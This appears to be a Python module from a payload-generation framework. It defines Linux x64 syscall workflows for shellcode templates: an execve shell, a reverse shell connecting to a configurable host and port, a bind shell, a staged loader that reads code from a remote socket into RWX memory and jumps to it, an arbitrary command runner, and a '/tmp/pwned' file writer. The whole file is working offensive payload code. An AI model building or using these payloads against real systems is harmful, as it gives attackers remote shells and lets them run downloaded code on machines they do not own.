"""Linux x64 reference workflows using the Syscall IR node.

Reference workflows:
  - execve_shell: execve("/bin/sh", NULL, NULL)
  - reverse_shell: socket, connect, dup2 x3, execve("/bin/sh")
  - bind_shell: socket, bind, listen, accept, dup2 x3, execve("/bin/sh")
  - staged_socket: socket, connect, mmap RWX, read loop, jump to buffer
  - exec_command: execve("/bin/sh", ["/bin/sh", "-c", cmd], NULL)
  - file_write: open, write, close, exit
"""
from __future__ import annotations

import socket as _socket
import struct as _struct

from ..payload_templates.base import TemplateConfig
from .ir import (
    AddressOf,
    AllocateLocal,
    AllocateStruct,
    Block,
    CallBuffer,
    Compare,
    ConstructString,
    DefineConstant,
    Immediate,
    Input,
    Jump,
    NameRef,
    StoreLocal,
    SuccessPredicate,
    Syscall,
    Terminate,
    TerminateStyle,
    Workflow,
    WriteStructField,
    ZeroStruct,
)
from .reference import WorkflowTemplate
from .validator import validate


def build_linux_execve_shell_workflow() -> Workflow:
    """execve("/bin/sh", NULL, NULL)."""
    return Workflow(
        name="ir_linux_execve_shell",
        blocks=(
            Block("entry", (
                ConstructString("shell", "/bin/sh"),
                Syscall(
                    number=59,
                    arguments=(
                        AddressOf("shell"),
                        Immediate(0),
                        Immediate(0),
                    ),
                ),
                Terminate(TerminateStyle.HANG),
            )),
        ),
        entry="entry",
    )


class IRLinuxExecveShellTemplate(WorkflowTemplate):
    def __init__(self) -> None:
        super().__init__(build_linux_execve_shell_workflow())

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [("Shell", "/bin/sh")]


def build_linux_reverse_shell_workflow(
    lhost: str = "127.0.0.1",
    lport: int = 4444,
) -> Workflow:
    """socket -> connect -> dup2 x3 -> execve("/bin/sh")."""
    ip_packed = _struct.unpack("!I", _socket.inet_aton(lhost))[0]
    port_be = _struct.unpack("!H", _struct.pack("!H", lport))[0]

    return Workflow(
        name="ir_linux_reverse_shell",
        blocks=(
            Block("entry", (
                Syscall(
                    number=41,
                    arguments=(Immediate(2), Immediate(1), Immediate(0)),
                    result="sockfd",
                ),
                Compare(
                    "sockfd",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="connect_phase",
                ),
            )),
            Block("connect_phase", (
                AllocateStruct("addr", "sockaddr_in"),
                ZeroStruct("addr"),
                WriteStructField("addr", "sin_family", Immediate(2)),
                WriteStructField("addr", "sin_port", Immediate(port_be)),
                WriteStructField("addr", "sin_addr", Immediate(ip_packed)),
                Syscall(
                    number=42,
                    arguments=(
                        NameRef("sockfd"),
                        AddressOf("addr"),
                        Immediate(16),
                    ),
                    result="conn_ret",
                ),
                Compare(
                    "conn_ret",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="dup_phase",
                ),
            )),
            Block("dup_phase", (
                Syscall(33, (NameRef("sockfd"), Immediate(2))),
                Syscall(33, (NameRef("sockfd"), Immediate(1))),
                Syscall(33, (NameRef("sockfd"), Immediate(0))),
                Jump("exec_phase"),
            )),
            Block("exec_phase", (
                ConstructString("shell", "/bin/sh"),
                Syscall(
                    number=59,
                    arguments=(
                        AddressOf("shell"),
                        Immediate(0),
                        Immediate(0),
                    ),
                ),
                Terminate(TerminateStyle.HANG),
            )),
            Block("fail", (
                Syscall(60, (Immediate(1),)),
                Terminate(TerminateStyle.HANG),
            )),
        ),
        entry="entry",
    )


class IRLinuxReverseShellTemplate(WorkflowTemplate):
    def __init__(self) -> None:
        super().__init__(build_linux_reverse_shell_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        lhost = config.lhost or "127.0.0.1"
        lport = config.lport or 4444
        return build_linux_reverse_shell_workflow(lhost, lport)

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [
            ("Connect-back IP", config.lhost or "127.0.0.1"),
            ("Connect-back port", str(config.lport or 4444)),
        ]


# ---------------------------------------------------------------------------
# bind_shell: socket, bind, listen, accept, dup2 x3, execve
# ---------------------------------------------------------------------------


def build_linux_bind_shell_workflow(
    lport: int = 4444,
) -> Workflow:
    """socket -> bind -> listen -> accept -> dup2 x3 -> execve("/bin/sh")."""
    port_be = _struct.unpack("!H", _struct.pack("!H", lport))[0]

    return Workflow(
        name="ir_linux_bind_shell",
        blocks=(
            Block("entry", (
                Syscall(
                    number=41,
                    arguments=(Immediate(2), Immediate(1), Immediate(0)),
                    result="srvfd",
                ),
                Compare(
                    "srvfd",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="bind_phase",
                ),
            )),
            Block("bind_phase", (
                AllocateStruct("addr", "sockaddr_in"),
                ZeroStruct("addr"),
                WriteStructField("addr", "sin_family", Immediate(2)),
                WriteStructField("addr", "sin_port", Immediate(port_be)),
                WriteStructField("addr", "sin_addr", Immediate(0)),
                Syscall(
                    number=49,
                    arguments=(
                        NameRef("srvfd"),
                        AddressOf("addr"),
                        Immediate(16),
                    ),
                    result="bind_ret",
                ),
                Compare(
                    "bind_ret",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="listen_phase",
                ),
            )),
            Block("listen_phase", (
                Syscall(
                    number=50,
                    arguments=(NameRef("srvfd"), Immediate(1)),
                    result="listen_ret",
                ),
                Compare(
                    "listen_ret",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="accept_phase",
                ),
            )),
            Block("accept_phase", (
                Syscall(
                    number=43,
                    arguments=(NameRef("srvfd"), Immediate(0), Immediate(0)),
                    result="clifd",
                ),
                Compare(
                    "clifd",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="dup_phase",
                ),
            )),
            Block("dup_phase", (
                Syscall(33, (NameRef("clifd"), Immediate(2))),
                Syscall(33, (NameRef("clifd"), Immediate(1))),
                Syscall(33, (NameRef("clifd"), Immediate(0))),
                Jump("exec_phase"),
            )),
            Block("exec_phase", (
                ConstructString("shell", "/bin/sh"),
                Syscall(
                    number=59,
                    arguments=(
                        AddressOf("shell"),
                        Immediate(0),
                        Immediate(0),
                    ),
                ),
                Terminate(TerminateStyle.HANG),
            )),
            Block("fail", (
                Syscall(60, (Immediate(1),)),
                Terminate(TerminateStyle.HANG),
            )),
        ),
        entry="entry",
    )


class IRLinuxBindShellTemplate(WorkflowTemplate):
    def __init__(self) -> None:
        super().__init__(build_linux_bind_shell_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        lport = config.lport or 4444
        return build_linux_bind_shell_workflow(lport)

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [
            ("Bind port", str(config.lport or 4444)),
        ]


# ---------------------------------------------------------------------------
# staged_socket: socket, connect, mmap RWX, read loop, jump to buffer
# ---------------------------------------------------------------------------


def build_linux_staged_socket_workflow(
    lhost: str = "127.0.0.1",
    lport: int = 4444,
) -> Workflow:
    """socket -> connect -> mmap RWX -> read stage -> jump to stage."""
    ip_packed = _struct.unpack("!I", _socket.inet_aton(lhost))[0]
    port_be = _struct.unpack("!H", _struct.pack("!H", lport))[0]

    # mmap constants: PROT_READ|PROT_WRITE|PROT_EXEC = 7
    # MAP_PRIVATE|MAP_ANONYMOUS = 0x22
    mmap_size = 0x1000

    return Workflow(
        name="ir_linux_staged_socket",
        blocks=(
            Block("entry", (
                Syscall(
                    number=41,
                    arguments=(Immediate(2), Immediate(1), Immediate(0)),
                    result="sockfd",
                ),
                Compare(
                    "sockfd",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="connect_phase",
                ),
            )),
            Block("connect_phase", (
                AllocateStruct("addr", "sockaddr_in"),
                ZeroStruct("addr"),
                WriteStructField("addr", "sin_family", Immediate(2)),
                WriteStructField("addr", "sin_port", Immediate(port_be)),
                WriteStructField("addr", "sin_addr", Immediate(ip_packed)),
                Syscall(
                    number=42,
                    arguments=(
                        NameRef("sockfd"),
                        AddressOf("addr"),
                        Immediate(16),
                    ),
                    result="conn_ret",
                ),
                Compare(
                    "conn_ret",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="mmap_phase",
                ),
            )),
            Block("mmap_phase", (
                DefineConstant("mmap_prot", 7),
                DefineConstant("mmap_flags", 0x22),
                Syscall(
                    number=9,
                    arguments=(
                        Immediate(0),
                        Immediate(mmap_size),
                        NameRef("mmap_prot"),
                        NameRef("mmap_flags"),
                        Immediate(0xFFFFFFFF),
                        Immediate(0),
                    ),
                    result="buf",
                ),
                Compare(
                    "buf",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="read_phase",
                ),
            )),
            Block("read_phase", (
                Syscall(
                    number=0,
                    arguments=(
                        NameRef("sockfd"),
                        NameRef("buf"),
                        Immediate(mmap_size),
                    ),
                    result="nread",
                ),
                Compare(
                    "nread",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="exec_stage",
                ),
            )),
            Block("exec_stage", (
                CallBuffer("buf"),
            )),
            Block("fail", (
                Syscall(60, (Immediate(1),)),
                Terminate(TerminateStyle.HANG),
            )),
        ),
        entry="entry",
    )


class IRLinuxStagedSocketTemplate(WorkflowTemplate):
    def __init__(self) -> None:
        super().__init__(build_linux_staged_socket_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        lhost = config.lhost or "127.0.0.1"
        lport = config.lport or 4444
        return build_linux_staged_socket_workflow(lhost, lport)

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [
            ("Stage server IP", config.lhost or "127.0.0.1"),
            ("Stage server port", str(config.lport or 4444)),
            ("Stage buffer", "4096 bytes (mmap RWX)"),
        ]


# ---------------------------------------------------------------------------
# exec_command: execve("/bin/sh", ["/bin/sh", "-c", cmd], NULL)
# ---------------------------------------------------------------------------


def build_linux_exec_command_workflow(
    command: str = "id",
) -> Workflow:
    """execve("/bin/sh", {"/bin/sh", "-c", command, NULL}, NULL).

    Constructs argv array on the stack pointing to the three strings,
    then calls execve with argv as the second argument.
    """
    return Workflow(
        name="ir_linux_exec_command",
        blocks=(
            Block("entry", (
                ConstructString("shell", "/bin/sh"),
                ConstructString("dash_c", "-c"),
                ConstructString("cmd", command),
                AllocateLocal("argv0"),
                AllocateLocal("argv1"),
                AllocateLocal("argv2"),
                AllocateLocal("argv3"),
                StoreLocal("argv0", AddressOf("shell")),
                StoreLocal("argv1", AddressOf("dash_c")),
                StoreLocal("argv2", AddressOf("cmd")),
                StoreLocal("argv3", Immediate(0)),
                Syscall(
                    number=59,
                    arguments=(
                        AddressOf("shell"),
                        AddressOf("argv0"),
                        Immediate(0),
                    ),
                ),
                Terminate(TerminateStyle.HANG),
            )),
        ),
        entry="entry",
    )


class IRLinuxExecCommandTemplate(WorkflowTemplate):
    def __init__(self) -> None:
        super().__init__(build_linux_exec_command_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        command = config.command or "id"
        return build_linux_exec_command_workflow(command)

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [
            ("Command", config.command or "id"),
        ]


# ---------------------------------------------------------------------------
# file_write: open, write, close, exit
# ---------------------------------------------------------------------------


def build_linux_file_write_workflow(
    dst_path: str = "/tmp/pwned",
    content: str = "pwned\n",
) -> Workflow:
    """open(path, O_WRONLY|O_CREAT|O_TRUNC, 0644) -> write -> close -> exit."""
    # O_WRONLY=1 | O_CREAT=0x40 | O_TRUNC=0x200 = 0x241
    open_flags = 0x241
    # mode 0644 = 0x1A4
    file_mode = 0x1A4

    return Workflow(
        name="ir_linux_file_write",
        blocks=(
            Block("entry", (
                ConstructString("fpath", dst_path),
                ConstructString("fcontent", content),
                DefineConstant("open_flags", open_flags),
                DefineConstant("file_mode", file_mode),
                Syscall(
                    number=2,
                    arguments=(
                        AddressOf("fpath"),
                        NameRef("open_flags"),
                        NameRef("file_mode"),
                    ),
                    result="fd",
                ),
                Compare(
                    "fd",
                    SuccessPredicate.SIGNED_NEGATIVE,
                    true_block="fail",
                    false_block="write_phase",
                ),
            )),
            Block("write_phase", (
                DefineConstant("content_len", len(content)),
                Syscall(
                    number=1,
                    arguments=(
                        NameRef("fd"),
                        AddressOf("fcontent"),
                        NameRef("content_len"),
                    ),
                ),
                Syscall(
                    number=3,
                    arguments=(NameRef("fd"),),
                ),
                Syscall(60, (Immediate(0),)),
                Terminate(TerminateStyle.HANG),
            )),
            Block("fail", (
                Syscall(60, (Immediate(1),)),
                Terminate(TerminateStyle.HANG),
            )),
        ),
        entry="entry",
    )


class IRLinuxFileWriteTemplate(WorkflowTemplate):
    def __init__(self) -> None:
        super().__init__(build_linux_file_write_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        dst_path = config.dst_path or "/tmp/pwned"
        command = config.command or "pwned\n"
        return build_linux_file_write_workflow(dst_path, command)

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [
            ("File path", config.dst_path or "/tmp/pwned"),
            ("Content", config.command or "pwned\\n"),
        ]
